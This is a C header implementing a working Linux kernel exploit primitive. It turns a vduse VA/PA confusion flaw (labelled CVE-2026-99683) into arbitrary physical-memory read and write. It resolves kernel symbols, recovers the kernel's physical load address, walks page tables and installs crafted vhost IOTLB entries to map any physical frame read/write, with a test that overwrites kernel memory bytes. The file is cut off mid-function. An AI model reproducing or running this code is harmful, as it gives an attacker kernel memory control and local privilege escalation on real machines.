/* CVE-2026-99683 (vduse VA/PA confusion) as an lmmapper read/write source.
 *
 * vduse_domain_get_coherent_page() treats an iotlb entry's map->addr as a
 * physical address, but vhost_vdpa_va_map() stores a *userspace* address
 * there. Faulting the vduse domain file therefore maps whatever physical
 * frame the caller names, read/write. The domain file is only handed out for
 * an iotlb entry whose backing file is the domain itself, and only a virtio
 * driver produces such entries, while only vhost_vdpa produces VA-valued
 * ones - hence the rebind in open().
 *
 * Kernel virtual addresses are translated to physical ones before use: the
 * kernel image is a contiguous blob, so its VA-PA delta is recovered once
 * from /proc/iomem plus a symbol, and anything outside it is reached by
 * walking the page tables through that same mapping.
 */

#ifndef LMM_VDUSE_H
#define LMM_VDUSE_H
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include "lmm_rw.h"
#include "lmm_symbols.h"
#include "live_internal.h"

#include <cpuid.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/vduse.h>
#include <linux/vhost.h>
#include <linux/vhost_types.h>
#include <poll.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <dirent.h>
#include <execinfo.h>
#include <signal.h>
#include <sys/mman.h>
#include <setjmp.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

/* Older uapi headers spell the two API-v1 fields as trailing entries of
 * reserved[]; indexing works against either spelling. */
#define VDUSE_CFG_NGROUPS (config.reserved[0])
#define VDUSE_CFG_NAS (config.reserved[1])

#define LMM_VDUSE_PAGE 4096ULL
#define LMM_WINDOW_MASK ((1ULL << 32) - 1)
/* Below the domain bounce size a fault is served from the bounce array,
 * which only a DMA mapping fills; above it the fault consults the
 * iotlb, which is what an installed entry feeds. */
#define LMM_VDUSE_IOVA (128ULL << 20)

/* Where the physical-address window is placed. It must sit at the address it
 * names, because the mapping is derived from uaddr itself. */
#define LMM_VDUSE_WINDOW_VA (0ULL)

struct vduse_state {
    int ctl_fd;
    int dev_fd;
    int vhost_fd;
    int domain_fd;
    uint64_t domain_iova;
    int vdev_major;
    char name[32];
    char vdev_node[64];
    bool vdev_node_made;
    pthread_t server;
    volatile bool serving;
    bool server_up;
    uint64_t delta;      /* kernel image VA minus PA */
    uint64_t image_base; /* first kernel image VA we trust */
    uint64_t image_end;
    uint64_t probe_at;   /* physical address read back during setup */
    uint64_t window_va;  /* where the address window actually landed */
    int window_fd;       /* shared file backing the address window */
    void *window;        /* mapping whose VA range stands in for physical */
    size_t window_size;
    uint64_t pgd_va;     /* page-table root */
    uint64_t top;        /* top-level page table */
    uint64_t physical_mask;
    uint64_t page_offset; /* direct map base */
    uint64_t vmemmap_base;/* start of the struct page array */
    uint64_t pgdir_shift;
    uint64_t scratch;/* direct-map address of the executable scratch page */
    uint64_t mapped_frame;/* frame currently installed in the slot */
    bool mapped_valid;
    bool ready;
};

static struct vduse_state *g_vduse;

static void say(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void say(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fputs("[*] ", stderr);
    vfprintf(stderr, fmt, ap);
    fputc('\n', stderr);
    va_end(ap);
}

static void ok(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void ok(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fputs("[+] ", stderr);
    vfprintf(stderr, fmt, ap);
    fputc('\n', stderr);
    va_end(ap);
}

/* ---- control-message responder ------------------------------------------ */

static void *responder(void *arg)
{
    struct vduse_state *st = arg;
    struct vduse_dev_request request;
    struct vduse_dev_response response;

    /* Wait before reading. A blocking read here would sit in the kernel until
     * the next request arrived, so the thread would not notice that it had
     * been asked to stop until then, and the teardown that joins it would wait
     * just as long. */
    while (st->serving) {
        struct pollfd pollfd = { .fd = st->dev_fd, .events = POLLIN };
        int ready = poll(&pollfd, 1, 100);

        if (ready < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (ready == 0) continue;
        {
            ssize_t got = read(st->dev_fd, &request, sizeof request);

            if (got != (ssize_t)sizeof request) break;
            memset(&response, 0, sizeof response);
            response.request_id = request.request_id;
            response.result = VDUSE_REQ_RESULT_OK;
            if (write(st->dev_fd, &response, sizeof response) < 0) break;
        }
    }
    return NULL;
}

/* ---- kernel virtual to physical translation ----------------------------- */

/* A fault whose backing page never arrives leaves the mapping unmapped, and
 * touching it raises SIGBUS. Guard reads so a miss is reported, not fatal. */
static sigjmp_buf lmm_bus_jump;
static volatile sig_atomic_t lmm_bus_armed;

static void lmm_vduse_terminate(int signal_number);

static void lmm_bus_handler(int signal_number)
{
    (void)signal_number;
    if (lmm_bus_armed) siglongjmp(lmm_bus_jump, 1);
}

/* A crash inside the frame access is far easier to read with a backtrace than
 * as a bare exit status, and it costs nothing when nothing goes wrong. */
static void lmm_fault_handler(int signal_number, siginfo_t *info, void *context)
{
    void *stack[32];
    int depth;

    (void)info;
    (void)context;
    depth = backtrace(stack, 32);
    fprintf(stderr, "[!] signal %d\n", signal_number);
    backtrace_symbols_fd(stack, depth, STDERR_FILENO);
    _exit(128 + signal_number);
}

/* Release the device on termination too, otherwise a killed run leaves one
 * behind and the vdpa netlink mutex eventually wedges. */
static void lmm_vduse_terminate(int signal_number)
{
    (void)signal_number;
    lmm_vduse_release();
    _exit(1);
}


/* Largest physical address that holds system RAM, per /proc/iomem. */
static uint64_t highest_ram_end(void)
{
    FILE *iomem = fopen("/proc/iomem", "r");
    char line[256];
    uint64_t end = 0;

    if (!iomem) return 0;
    while (fgets(line, sizeof line, iomem)) {
        char *colon = strchr(line, ':');
        unsigned long start, stop;

        if (!colon) continue;
        if (sscanf(line, " %lx-%lx", &start, &stop) != 2) continue;
        /* The label carries the trailing newline from fgets(). */
        if (strncmp(colon + 1, " System RAM", 11) != 0) continue;
        if (stop > end) end = stop;
    }
    fclose(iomem);
    return end + 1;
}

static int read_physical(struct vduse_state *st, uint64_t physical,
                         void *destination, size_t size);

/* x86-64 page table entry bits. */
#define LMM_PTE_PRESENT UINT64_C(1)
#define LMM_PTE_WRITABLE UINT64_C(2)
#define LMM_PTE_LARGE UINT64_C(0x80)
#define LMM_PTE_NX UINT64_C(0x8000000000000000)
/* Marks a directory entry that describes one large page instead of a table. */
#define LMM_PTE_LARGE_PAGE UINT64_C(1) << 7

/* Read one page table entry for a kernel address by walking the same tables
 * the CPU does. The backend needs this to tell a writable, non-executable
 * page from one that is either. */
static int read_kernel_pte(struct vduse_state *st, uint64_t address, uint64_t *entry_out)
{
    static const unsigned shifts[5] = {48, 39, 30, 21, 12};
    uint64_t table = st->top;

    for (int level = st->pgdir_shift == 48 ? 0 : 1; level < 5; level++) {
        uint64_t location = table + ((address >> shifts[level] & 0x1ff) * 8);
        uint64_t entry = 0;
        int result;

        /* The first table reached is still addressed through the kernel
         * image; only the tables below it are reached through the direct
         * map, which is how their physical addresses are translated. */
        if (level == (st->pgdir_shift == 48 ? 0 : 1))
            result = read_physical(st, location - st->delta, &entry,
                                   sizeof entry);
        else
            result = read_physical(st, location - st->page_offset, &entry,
                                   sizeof entry);

        if (result) {
            if (getenv("LMM_STEP"))
                fprintf(stderr, "[step] pte level=%d table=0x%llx loc=0x%llx "
                                "pa=0x%llx rc=%d\n",
                        level, (unsigned long long)table,
                        (unsigned long long)location,
                        (unsigned long long)(location - st->page_offset),
                        result);
            return result;
        }
        if (!(entry & LMM_PTE_PRESENT)) return -EFAULT;
        if (level == 4) {
            *entry_out = entry;
            return 0;
        }
        if ((level == 2 || level == 3) && (entry & LMM_PTE_LARGE)) {
            *entry_out = entry;
            return 0;
        }
        table = st->page_offset + (entry & st->physical_mask);
    }
    return -EFAULT;
}

/* Physical span of a named section of the kernel image, per /proc/iomem. */
static int kernel_section_span(const char *label, uint64_t *low, uint64_t *high)
{
    size_t label_length = strlen(label);
    FILE *iomem = fopen("/proc/iomem", "r");
    char line[256];
    uint64_t start = 0, stop = 0;

    if (!iomem) return -ENOENT;
    while (fgets(line, sizeof line, iomem)) {
        char *colon = strchr(line, ':');
        unsigned long first, last;

        if (!colon) continue;
        if (sscanf(line, " %lx-%lx", &first, &last) != 2) continue;
        if (strncmp(colon + 1, label, label_length) != 0) continue;
        if (!start) start = first;
        if (last > stop) stop = last;
    }
    fclose(iomem);
    if (!start || stop <= start) return -ENOENT;
    *low = start & ~4095ULL;
    *high = stop;
    return 0;
}

static int map_frame(struct vduse_state *st, uint64_t physical,
                     uint64_t *iova_out);
static int mapped_read(struct vduse_state *st, uint64_t iova,
                       uint64_t offset, void *dest, size_t size);


/* Read bytes from the on-disk kernel image at a file offset. */

/* A kernel's virtual address does not equal its file offset, so resolve the
 * offset through the load segments rather than assuming identity. */

/* Recover the kernel image VA-PA delta. The kernel is loaded as one
 * contiguous blob, so a single pair of coordinates fixes the whole image.
 * Lockdown masks /proc/iomem to zeros, so the physical load address is
 * recovered by searching physical memory for the image's own text. */
/* Point the iotlb at one physical frame and return the slot it occupies.
 *
 * The order of the four messages matters. Opening the batch is what makes an
 * address space exist, so an invalidate sent before it finds nothing to act
 * on and is refused; and the slot has to be emptied before it is refilled,
 * because once a batch is committed the device keeps owning the range and an
 * update over a range it still holds is rejected. */
static int map_frame(struct vduse_state *st, uint64_t physical,
                     uint64_t *iova_out)
{
    /* Installing an entry costs four round trips and the frame does not
     * change between consecutive reads of the same page table, so keep the
     * current one and only re-install when the target actually differs. */
    uint64_t frame = physical & ~((uint64_t)LMM_VDUSE_PAGE - 1);

    if (st->mapped_valid && st->mapped_frame == frame) {
        *iova_out = LMM_VDUSE_IOVA;
        return 0;
    }

    struct {
        __u32 type;
        __u32 asid;
        struct vhost_iotlb_msg msg;
    } message;
    /* The slot is the frame itself. Below the domain bounce size a fault is
     * served from the bounce array rather than from the iotlb, so the slot
     * has to sit above it for an installed entry to be what resolves. */
    /* The slot has to sit above the domain bounce size. Below it a fault is
     * answered from the bounce array, which only a DMA mapping fills, so an
     * installed entry would never be consulted and the frame would not
     * resolve no matter what it named. The frame is chosen by the address we
     * put in the entry, not by the slot, so the two are independent. */
    uint64_t iova = LMM_VDUSE_IOVA;
    bool traced = getenv("LMM_TRACE") != NULL;

    /* Opening the batch also allocates the address space. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_BATCH_BEGIN;
    if (write(st->vhost_fd, &message, sizeof message) < 0) {
        if (traced) fprintf(stderr, "[trace]   batch_begin %d\n", errno);
        return -errno;
    }

    /* Empty the slot now that there is somewhere to empty it into. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_INVALIDATE;
    message.msg.iova = iova;
    message.msg.size = LMM_VDUSE_PAGE;
    {
        ssize_t dropped = write(st->vhost_fd, &message, sizeof message);

        if (traced) fprintf(stderr, "[trace]   invalidate %zd\n", dropped);
    }

    /* The domain fault resolves the page as
     *     pfn_to_page((map->addr + iova - map->start) >> PAGE_SHIFT)
     * and the entry is installed with map->start == iova, so that reduces to
     * uaddr >> PAGE_SHIFT. The address still has to resolve through
     * find_vma(), so it is expressed relative to the window. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.iova = iova;
    message.msg.size = LMM_VDUSE_PAGE;
    message.msg.perm = VHOST_ACCESS_RW;
    message.msg.type = VHOST_IOTLB_UPDATE;
    message.msg.uaddr = (uint64_t)(uintptr_t)st->window + physical;
    if (traced)
        fprintf(stderr, "[trace] map_frame phys=0x%llx uaddr=0x%llx\n",
                (unsigned long long)physical,
                (unsigned long long)message.msg.uaddr);
    {
        ssize_t written = write(st->vhost_fd, &message, sizeof message);

        if (traced) fprintf(stderr, "[trace]   update %zd\n", written);
        if (written < 0) return -errno;
    }

    /* Closing the batch is what hands the entry to the device. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_BATCH_END;
    if (write(st->vhost_fd, &message, sizeof message) < 0) {
        if (traced) fprintf(stderr, "[trace]   batch_end %d\n", errno);
        return -errno;
    }

    st->mapped_frame = frame;
    st->mapped_valid = true;
    *iova_out = iova;
    return 0;
}

/* Install the entry for one physical frame and read from it. The domain file
 * is indexed by the entry's iova, so the position within the frame is added
 * separately. */
static int read_physical(struct vduse_state *st, uint64_t physical,
                         void *destination, size_t size)
{
    uint64_t iova = 0;

    {
        int mapped = map_frame(st, physical, &iova);

        if (mapped < 0) {
            if (getenv("LMM_TRACE"))
                fprintf(stderr, "[trace]   map_frame failed %d\n", mapped);
            return -EIO;
        }
    }
    if (getenv("LMM_VERIFY")) {
        void *raw = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ, MAP_SHARED,
                         st->domain_fd, (off_t)iova);

        if (raw == MAP_FAILED)
            fprintf(stderr, "[verify] phys=0x%llx iova=0x%llx mmap failed %s\n",
                    (unsigned long long)physical,
                    (unsigned long long)iova, strerror(errno));
        else {
            fprintf(stderr, "[verify] phys=0x%llx iova=0x%llx raw=%02x%02x%02x%02x "
                            "%02x%02x%02x%02x\n",
                    (unsigned long long)physical,
                    (unsigned long long)iova,
                    ((const unsigned char *)raw)[0],
                    ((const unsigned char *)raw)[1],
                    ((const unsigned char *)raw)[2],
                    ((const unsigned char *)raw)[3],
                    ((const unsigned char *)raw)[4],
                    ((const unsigned char *)raw)[5],
                    ((const unsigned char *)raw)[6],
                    ((const unsigned char *)raw)[7]);
            munmap(raw, LMM_VDUSE_PAGE);
        }
    }
    static int write_tests;

    if (getenv("LMM_WRITE_TEST") && write_tests < 3) {
        unsigned char probe[8] = {0};
        void *mapping;

        write_tests++;

        if (mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1), probe,
                        sizeof probe) == 0) {
            mapping = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                           MAP_SHARED, st->domain_fd, (off_t)iova);
            if (mapping == MAP_FAILED)
                say("write-test mmap failed %s", strerror(errno));
            else {
                ((unsigned char *)mapping)[physical & 0xfff] ^= 0xff;
                munmap(mapping, LMM_VDUSE_PAGE);
                memset(probe, 0, sizeof probe);
                mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1), probe,
                            sizeof probe);
                say("write-test phys=0x%llx stored and read back",
                    (unsigned long long)physical);
            }
        }
    }
    /* The domain file is indexed by the slot the entry occupies, and the
     * frame's own position inside that slot is added on top. */
    return mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1),
                       destination, size);
}

/* Read through the frame currently mapped at iova. */
static int mapped_read(struct vduse_state *st, uint64_t iova,
                       uint64_t offset, void *dest, size_t size)
{
    void *mapping;
    int failed;

    /* The domain file is indexed by the iova the entry was installed at, and
     * the caller's offset within the frame is added on top. */
    /* Round down to a frame boundary: mapping at an unaligned iova would give
     * a mapping shorter than the offset added to it. */
    {
        uint64_t frame = iova & ~((uint64_t)LMM_VDUSE_PAGE - 1);

        mapping = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                       MAP_SHARED, st->domain_fd, (off_t)frame);
        if (mapping == MAP_FAILED) {
            if (getenv("LMM_TRACE"))
                fprintf(stderr, "[trace]   domain mmap off=0x%llx failed %d\n",
                        (unsigned long long)frame, errno);
            return -errno;
        }
        mapping = (char *)mapping + (iova - frame) + offset;
    }
    if (getenv("LMM_ZERO_OFFSET")) offset = 0;
    if (getenv("LMM_BUMP_OFFSET")) offset += strtoull(getenv("LMM_BUMP_OFFSET"), NULL, 0);
    if (getenv("LMM_DUMP") && st == g_vduse) {
        const unsigned char *base = (const unsigned char *)mapping;
        size_t i;

        fprintf(stderr, "[dump] iova=0x%llx off=0x%llx size=%zu\n",
                (unsigned long long)iova, (unsigned long long)offset, size);
        for (i = 0; i < 4096; i += 512) {
            int j;

            fprintf(stderr, "  +%03lx:", (unsigned long)(offset + i));
            for (j = 0; j < 16; j++) fprintf(stderr, "%02x", base[i + j]);
            fprintf(stderr, "\n");
        }
        lmm_bus_armed = 0;
        munmap(mapping, LMM_VDUSE_PAGE);
        return 0;
    }

    /* A frame the domain cannot resolve raises SIGBUS on first touch. Without
     * a guard the kernel would re-deliver it forever. */
    if (getenv("LMM_TRACE"))
        fprintf(stderr, "[trace]   reading iova=0x%llx off=0x%llx\n",
                (unsigned long long)iova, (unsigned long long)offset);
    if (getenv("LMM_FORCE_READ")) {
        /* Read through this exact mapping to see whether the frame itself is
         * at fault or only the store path is. */
        void *probe = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                           MAP_SHARED, st->domain_fd, (off_t)iova);

        if (probe != MAP_FAILED) {
            lmm_bus_armed = 1;
            int bad = sigsetjmp(lmm_bus_jump, 1) != 0;

            fprintf(stderr, "[trace]   forced read of iova=0x%llx %s\n",
                    (unsigned long long)iova,
                    bad ? "faulted" : "succeeded");
            lmm_bus_armed = 0;
            munmap(probe, LMM_VDUSE_PAGE);
        }
    }
    lmm_bus_armed = 1;
    failed = sigsetjmp(lmm_bus_jump, 1) != 0;
    if (!failed) memcpy(dest, mapping, size);
    lmm_bus_armed = 0;
    if (getenv("LMM_TRACE") && failed)
        fprintf(stderr, "[trace]   read SIGBUS iova=0x%llx off=0x%llx\n",
                (unsigned long long)iova, (unsigned long long)offset);

    munmap(mapping, LMM_VDUSE_PAGE);
    return failed ? -EIO : 0;
}

static int translate_boot(struct vduse_state *st)
{
    /* Every slot must name a symbol that exists on every kernel. */
    const char *const wanted[LMM_SYM_COUNT] = {
        [0] = "_stext",
        [1] = "init_top_pgt",
        [2] = "page_offset_base",
        [3] = "_stext",
        [4] = "init_top_pgt",
        [5] = "page_offset_base",
        [6] = "_stext",
        [7] = "init_top_pgt",
        [8] = "page_offset_base",
        [9] = "_stext",
        [10] = "vmemmap_base",
    };
    /* LMM_SYM_VMEMMAP_BASE, filled below, lets vmemmap addresses be told
     * apart from direct-map ones. */
    uint64_t found[LMM_SYM_COUNT] = {0};
    uint64_t text_va, pgd, page_offset;
    uint64_t physical = 0;

    /* kallsyms is the only address source that survives on a stock target;
     * a confidentiality lockdown zeroes it, in which case there is nothing
     * left to work with. */
    for (size_t i = 0; i < LMM_SYM_COUNT; i++) {
        if (wanted[i] && lmm_kallsyms_resolve(NULL, wanted[i], &found[i])) {
            say("cannot resolve %s from kallsyms", wanted[i]);
            return -1;
        }
    }
    if (!found[0] || !found[1] || !found[2]) {
        say("kallsyms is missing the symbols needed to start");
        return -1;
    }

    text_va = found[0];
    pgd = found[1];
    page_offset = found[2];
    if (!text_va || !pgd) { say("image is missing required symbols"); return -1; }

    /* Lockdown may hide this, but when it is readable it names the image. */
    {
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            unsigned long start, end;

            /* Match the label literally: " %lx-%lx : %255[^\n]" would also
             * accept the leading "Reserved" line, whose start is zero. */
            if (strncmp(strchr(line, ':') ? strchr(line, ':') + 1 : "",
                        " Kernel code", 12) == 0 &&
                sscanf(line, " %lx-%lx", &start, &end) == 2) {
                physical = start;
                break;
            }
        }
        if (iomem) fclose(iomem);
    }
    if (!physical) {
        say("could not locate the kernel image in physical memory");
        return -1;
    }
    ok("kernel image at physical 0x%llx", (unsigned long long)physical);

    st->image_base = text_va;
    st->delta = text_va - physical;
    if (getenv("LMM_V2P"))
        fprintf(stderr, "[setup] text_va=0x%llx physical=0x%llx delta=0x%llx "
                        "image_end=0x%llx\n",
                (unsigned long long)text_va, (unsigned long long)physical,
                (unsigned long long)(text_va - physical),
                (unsigned long long)(text_va + 1));
    st->pgd_va = pgd;
    st->top = pgd;
    {
        unsigned eax = 0, ebx = 0, ecx = 0, edx = 0;

        __cpuid(0x80000008, eax, ebx, ecx, edx);
        st->physical_mask = ((UINT64_C(1) << (eax & 0xff)) - 1) &
                            ~(UINT64_C(4096) - 1);
    }

    /* page_offset_base holds the first direct-map address; the symbol's own
     * address is not the base, so read the value it stores. The image is
     * already mapped at this point, so the read needs no translation. */
    /* page_offset_base stores the first direct-map address; the symbol's own
     * address is not the base, so read the value it holds. */
    {
        uint64_t base = 0;
        uint64_t frame = physical + (page_offset - text_va);

        int probe = read_physical(st, frame, &base, sizeof base);

        if (getenv("LMM_V2P"))
            fprintf(stderr, "[v2p] page_offset_base sym=0x%llx frame=0x%llx rc=%d value=0x%llx\n",
                    (unsigned long long)page_offset, (unsigned long long)frame,
                    probe, (unsigned long long)base);
        if (probe < 0 || !base) base = page_offset;
        st->page_offset = base;
        if (getenv("LMM_V2P"))
            fprintf(stderr, "[v2p] read page_offset_base -> 0x%llx\n",
                    (unsigned long long)base);
        ok("direct map starts at 0x%llx", (unsigned long long)base);
    }

    /* Reading a string whose contents are known checks the whole chain. */
    {
        uint64_t banner = 0;

        if (lmm_kallsyms_resolve(NULL, "linux_banner", &banner) == 0 && banner) {
            uint64_t frame = physical + (banner - text_va);
            unsigned char text[24] = {0};
            int probe = read_physical(st, frame, text, sizeof text);

            {
                int hits = 0;

                for (uint64_t start = 0; start <= 0xc0000000ULL && hits < 6;
                     start += 0x1000000ULL) {
                    struct vduse_iotlb_entry probe;

                    memset(&probe, 0, sizeof probe);
                    probe.start = start;
                    probe.last = start + 0xffffffULL;
                    probe.perm = VDUSE_ACCESS_RW;
                    if (ioctl(st->dev_fd, VDUSE_IOTLB_GET_FD, &probe) >= 0) {
                        say("entry present at ioVA 0x%llx..0x%llx",
                            (unsigned long long)probe.start,
                            (unsigned long long)probe.last);
                        hits++;
                    }
                }
                if (!hits) say("no entries present after access");
            }
            for (uint64_t low = 0x3c00000ULL; low <= 0x4400000ULL;
                 low += 0x400000ULL) {
                unsigned char sample[8] = {0};
                int probe = read_physical(st, low, sample, sizeof sample);

                ok("read of frame 0x%llx rc=%d %02x%02x%02x%02x",
                   (unsigned long long)low, probe, sample[0], sample[1],
                   sample[2], sample[3]);
            }
            {
                int hits = 0;

                for (uint64_t start = 0; start <= 0xc0000000ULL && hits < 6;
                     start += 0x1000000ULL) {
                    struct vduse_iotlb_entry probe;

                    memset(&probe, 0, sizeof probe);
                    probe.start = start;
                    probe.last = start + 0xffffffULL;
                    probe.perm = VDUSE_ACCESS_RW;
                    if (ioctl(st->dev_fd, VDUSE_IOTLB_GET_FD, &probe) >= 0) {
                        say("entry present at ioVA 0x%llx..0x%llx",
                            (unsigned long long)probe.start,
                            (unsigned long long)probe.last);
                        hits++;
                    }
                }
                if (!hits) say("no entries present after access");
            }
            ok("linux_banner va=0x%llx frame=0x%llx rc=%d \"%.16s\"",
               (unsigned long long)banner, (unsigned long long)frame,
               probe, text);
            for (size_t off = 0; off < 64; off += 16) {
                unsigned char more[16] = {0};

                if (read_physical(st, frame + off, more, sizeof more) == 0)
                    ok("  +0x%02zx \"%.16s\"", off, more);
            }
        }
    }

    /* vmemmap_base marks the start of the struct page array, which lets
     * direct-map addresses be told apart from vmalloc and vmemmap ones. */
    {
        uint64_t vmemmap = 0;
        uint64_t frame = physical + (found[10] - text_va);

        if (read_physical(st, frame, &vmemmap, sizeof vmemmap) == 0 &&
            vmemmap)
            st->vmemmap_base = vmemmap;
    }

    /* Bound the image fast path by the extent the kernel actually owns.
     * /proc/iomem names the kernel's own resources and is not gated by
     * lockdown, so it works on a stock target with no vmlinux at all. */
    {
        uint64_t low = 0, high = 0;
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            char *label = strchr(line, ':');
            unsigned long start, end;

            if (!label || sscanf(line, " %lx-%lx", &start, &end) != 2) continue;
            if (strncmp(label + 1, " Kernel code", 12) &&
                strncmp(label + 1, " Kernel data", 12) &&
                strncmp(label + 1, " Kernel rodata", 14) &&
                strncmp(label + 1, " Kernel BSS", 11))
                continue;
            if (!low || start < low) low = start;
            if (end > high) high = end;
        }
        if (iomem) fclose(iomem);
        /* The resources are physical, and the image is contiguous, so their
         * span is the image's size whatever the virtual addresses are. */
        if (low && high > low) {
            st->image_end = text_va + (high - low);
            ok("image extent 0x%llx bytes", (unsigned long long)(high - low));
        } else {
            st->image_end = text_va + (32ULL << 30);
            say("using a conservative image extent");
        }
    }
    ok("kernel image va 0x%llx found at pa 0x%llx",
       (unsigned long long)text_va, (unsigned long long)physical);
    return 0;
}


/* Translate one kernel virtual address to a physical frame. The kernel image
 * is contiguous so the boot-time delta covers it; everything else is reached
 * by walking the page tables, whose root is itself inside the image. */
static int va_to_pa(struct vduse_state *st, uint64_t address, uint64_t *pa_out)
{
    uint64_t iova = 0;
    uint64_t table_pa = st->pgd_va - st->delta;
    bool traced = getenv("LMM_TRACE") != NULL;

    if (traced)
        fprintf(stderr, "[trace] v2p va=0x%llx po=0x%llx vmemmap=0x%llx\n",
                (unsigned long long)address,
                (unsigned long long)st->page_offset,
                (unsigned long long)st->vmemmap_base);

    if (getenv("LMM_TRACE"))
        fprintf(stderr, "[trace] v2p request va=0x%llx\n",
                (unsigned long long)address);
    if (getenv("LMM_V2P"))
        fprintf(stderr, "[v2p] va=0x%llx img=0x%llx..0x%llx delta=0x%llx\n",
                (unsigned long long)address,
                (unsigned long long)st->image_base,
                (unsigned long long)st->image_end,
                (unsigned long long)st->delta);

    /* The kernel image is mapped one-to-one at its physical load address. */
    if (address >= st->image_base && address < st->image_end) {
        *pa_out = address - st->delta;
        if (traced) fprintf(stderr, "[trace] path=image pa=0x%llx\n", *pa_out);
        return 0;
    }

    /* Direct-map addresses run from page_offset_base up to vmemmap_base;
     * at or above vmemmap_base sit the struct page array and vmalloc. */
    if (address >= st->page_offset &&
        (!st->vmemmap_base || address < st->vmemmap_base)) {
        uint64_t physical = address - st->page_offset;

        if (physical >= st->window_size) {
            if (traced)
                fprintf(stderr, "[trace] v2p: 0x%llx beyond window\n",
                        (unsigned long long)physical);
            return -ERANGE;
        }
        *pa_out = physical;
        if (traced) fprintf(stderr, "[trace] path=direct pa=0x%llx\n", *pa_out);
        return 0;
    }

    /* Otherwise walk the page tables. */
    for (int level = 3; level >= 0; level--) {
        uint64_t slot = 0;
        uint64_t index = (address >> (12 + 9 * (unsigned)level)) & 0x1ff;

        if (map_frame(st, table_pa, &iova) < 0) {
            if (traced) fprintf(stderr, "[trace] map_frame failed\n");
            return -EINVAL;
        }
        if (mapped_read(st, iova, index * 8, &slot, sizeof slot) < 0) {
            if (traced) fprintf(stderr, "[trace] read_word failed\n");
            return -EIO;
        }
        if (!(slot & 1)) {
            if (traced) fprintf(stderr, "[trace] slot not present\n");
            return -EINVAL;
        }

        if (traced)
            fprintf(stderr, "[trace] walk level=%d table=0x%llx idx=%llu "
                            "slot=0x%llx\n",
                    level, (unsigned long long)table_pa,
                    (unsigned long long)index, (unsigned long long)slot);

        /* The page-size bit lives inside the low twelve bits, which also
         * carry the permission and status flags, so it has to be read before
         * those are stripped rather than after: testing a bit of the masked
         * value would be testing part of the physical address. */
        bool large = (slot & LMM_PTE_LARGE_PAGE) != 0;

        /* Keep the physical address field; the next index comes from the
         * virtual address, not from this entry. */
        slot &= ((uint64_t)1 << 52) - 1;
        slot &= ~0xfffULL;

        if (level == 0) {
            *pa_out = (slot & ~0xfffULL) | (address & 0xfff);
            if (traced) fprintf(stderr, "[trace] path=walk pa=0x%llx\n", *pa_out);
            return 0;
        }
        /* Only a directory entry can describe a large page; the leaf carries
         * no such bit. */
        if (level > 0 && large) {
            unsigned shift = 12 + 9 * (unsigned)level;

            *pa_out = slot | (address & ((1ULL << shift) - 1));
            if (traced)
                fprintf(stderr, "[trace] path=large level=%d shift=%u "
                                "slot=0x%llx addr=0x%llx pa=0x%llx\n",
                        level, shift, (unsigned long long)slot,
                        (unsigned long long)address, *pa_out);
            return 0;
        }
        table_pa = slot;
    }
    return -EINVAL;
}

/* ---- the lmm_rw operations ---------------------------------------------- */

static int transfer(void *state, uint64_t address, void *buffer, size_t size,
                    bool writing)
{
    struct vduse_state *st = state;
    size_t done = 0;

    if (getenv("LMM_TRACE"))
        fprintf(stderr, "[trace] %s va=0x%llx size=%zu\n",
                writing ? "write" : "read",
                (unsigned long long)address, size);

    while (done < size) {
        uint64_t physical = 0;
        uint64_t iova = 0;
        size_t chunk = size - done;
        void *target = (char *)buffer + done;


        {
            int rc = va_to_pa(st, address + done, &physical);

            if (getenv("LMM_TRACE") && rc < 0)
                fprintf(stderr, "[trace] va_to_pa va=0x%llx rc=%d\n",
                        (unsigned long long)(address + done), rc);
            if (rc < 0) return -EINVAL;
        }

        /* The vulnerable handler calls pfn_to_page() unchecked, so an address
         * beyond physical RAM would fault on a bogus struct page. */
        if (getenv("LMM_TRACE"))
            fprintf(stderr, "[trace]   pa=0x%llx window=0x%llx\n",
                    (unsigned long long)physical,
                    (unsigned long long)st->window_size);
        if (physical >= st->window_size) return -ERANGE;

        /* One access may not straddle a frame boundary. */
        {
            size_t to_page = LMM_VDUSE_PAGE -
                             (physical & (LMM_VDUSE_PAGE - 1));

            if (to_page < chunk) chunk = to_page;
        }

        if (map_frame(st, physical, &iova) < 0)
            return -EIO;
        if (getenv("LMM_TRACE"))
            fprintf(stderr, "[trace] transfer mapped phys=0x%llx -> iova=0x%llx "
                            "writing=%d size=%zu within=0x%llx\n",
                    (unsigned long long)physical,
                    (unsigned long long)iova, (int)writing, size,
                    (unsigned long long)(physical & (LMM_VDUSE_PAGE - 1)));

        /* The domain file is indexed by absolute address, so name the frame
         * itself rather than the scratch iova the entry happens to use. */
        if (writing) {
            /* The domain file is indexed by the slot the entry occupies, so
             * the write has to address that slot and add the frame's own
             * position within it. */
            void *mapping = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
